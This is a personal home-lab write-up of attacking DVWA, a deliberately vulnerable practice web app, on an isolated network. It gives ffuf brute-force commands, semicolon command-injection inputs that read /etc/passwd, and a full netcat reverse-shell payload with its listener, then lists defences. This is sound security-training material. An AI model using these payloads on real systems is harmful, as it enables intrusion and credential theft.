# Home Lab Session — 26 April 2026

## Lab Setup

| Role | Machine | IP |
|---|---|---|
| Attacker | Kali Linux — ThinkPad T14s | 192.168.10.148 |
| Victim | 2015 MacBook Air — Ubuntu Server 24.04 | 192.168.10.145 |
| Network | Isolated lab via rooted Telstra DJA0231 (H0mL@b) | 192.168.10.0/24 |

---

## Part 1 — Ubuntu Server WiFi Fix (BCM4360)

The MacBook has a Broadcom BCM4360 chip which requires a proprietary driver not included in Ubuntu by default. Used USB phone tethering to get temporary internet access then installed the driver.

```bash
sudo apt install bcmwl-kernel-source -y
```

After reboot the inbuilt WiFi showed up as `wlp3s0`. Had to manually install `wpasupplicant` as it was missing, then configure netplan and wpa_supplicant to connect to the lab network.

```bash
# Generate wpa_supplicant config
wpa_passphrase "SSID" "PASSWORD" | sudo tee /etc/wpa_supplicant.conf

# Connect
sudo wpa_supplicant -B -i wlp3s0 -c /etc/wpa_supplicant.conf
sudo dhcpcd wlp3s0
```

Result: Connected to H0mL@b at -44 dBm signal strength with a stable IP.

---

## Part 2 — DVWA Setup

Installed full LAMP stack and DVWA on the victim machine.

```bash
sudo apt install -y apache2 mariadb-server php php-mysqli php-gd libapache2-mod-php git curl wget unzip python3 python3-pip nmap

sudo git clone https://github.com/digininja/DVWA /var/www/html/dvwa
sudo chmod -R 777 /var/www/html/dvwa

sudo mysql -u root -e "DROP USER IF EXISTS 'dvwa'@'localhost'; CREATE USER 'dvwa'@'localhost' IDENTIFIED BY 'p@ssw0rd'; GRANT ALL ON dvwa.* TO 'dvwa'@'localhost'; FLUSH PRIVILEGES;"

sudo systemctl enable apache2 mariadb
sudo systemctl restart apache2
```

Completed database setup via browser at `http://192.168.10.145/dvwa/setup.php`. DVWA fully operational and set to Low security.

---

## Part 3 — Brute Force Attack

**Tool used:** ffuf

**Target:** DVWA Brute Force module — `http://192.168.10.145/dvwa/vulnerabilities/brute/`

### Step 1 — Get session cookie

Log into DVWA, press F12, go to Storage > Cookies, copy the PHPSESSID value. This keeps the tool authenticated during the attack. The value changes every session so always grab a fresh one.

### Step 2 — Find failed response size

```bash
curl -b "PHPSESSID=YOUR_SESSION_ID; security=low" \
"http://192.168.10.145/dvwa/vulnerabilities/brute/?username=admin&password=wrongpassword&Login=Login" | wc -c
```

In this session the failed response size was **4735 bytes**.

### Step 3 — Run ffuf

```bash
ffuf -w /usr/share/wordlists/rockyou.txt \
-u "http://192.168.10.145/dvwa/vulnerabilities/brute/?username=admin&password=FUZZ&Login=Login" \
-b "PHPSESSID=YOUR_SESSION_ID; security=low" \
-fs 4735,4683
```

`-fs` filters out failed response sizes so only successful logins appear. Two sizes were needed — 4735 for standard failures and 4683 for false positives caused by special characters in some passwords.

### Result

```
password    [Status: 200, Size: 4778, Duration: 16ms]
```

Credentials found: **admin / password** in under 1 second at ~900 requests per second.

### Why other tools were tried

| Tool | Outcome |
|---|---|
| Hydra | Cookie formatting issues with colons in syntax |
| wfuzz | Worked but space handling in cookies caused errors |
| Burp Suite Intruder | Community Edition throttled, unusable for brute forcing |
| ffuf | Fastest and cleanest — recommended |

---

## Part 4 — Command Injection Attack

**Target:** DVWA Command Injection module

The module has a ping input field that passes user input directly to a system command with no sanitisation. A semicolon separates commands in Linux, allowing additional commands to be chained onto the legitimate ping.

### Basic injection

```
127.0.0.1; whoami
```
Output: `www-data` — confirms the web server user running the app.

```
127.0.0.1; id
```
Output: `uid=33(www-data) gid=33(www-data) groups=33(www-data)`

```
127.0.0.1; cat /etc/passwd
```
Output: Full list of all system user accounts — a file that should never be accessible through a web form.

### Reverse Shell

Escalated from single command execution to a full interactive shell on the victim machine controlled from Kali.

**Step 1 — Open a listener on Kali:**

```bash
nc -lvnp 4444
```

- `-l` listen for incoming connections
- `-v` verbose output
- `-n` no DNS lookup
- `-p 4444` listen on port 4444

**Step 2 — Inject the reverse shell payload into DVWA:**

```
127.0.0.1; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 192.168.10.148 4444 >/tmp/f
```

What this does:
- `rm /tmp/f` — removes any leftover file
- `mkfifo /tmp/f` — creates a named pipe to pass data between processes
- `cat /tmp/f|/bin/bash -i` — feeds the pipe into a live bash shell
- `2>&1` — merges error output with standard output
- `nc 192.168.10.148 4444 >/tmp/f` — sends the shell back to Kali on port 4444

**Result:** Full interactive shell on the victim machine from Kali.

```bash
whoami
# www-data
```

---

## Key Takeaways

**Brute Force**
Works because people use weak common passwords. No rate limiting or account lockout means unlimited attempts. Real protection requires account lockout, CAPTCHA, or MFA.

**Command Injection**
Works because raw user input is passed directly to system commands. A single semicolon is enough to chain arbitrary commands. Real protection requires input validation and allowlisting — never pass raw input to system commands.

**Reverse Shell**
The most powerful outcome of command injection. Instead of running one command at a time, the victim machine connects back to the attacker and hands over a full terminal. From here privilege escalation, persistence, and lateral movement become possible.

---

## Next Session

- SQL Injection on DVWA
- XSS on DVWA
- File Upload exploitation on DVWA

---

*All activity performed on owned hardware in an isolated private lab network. Legal and ethical.*
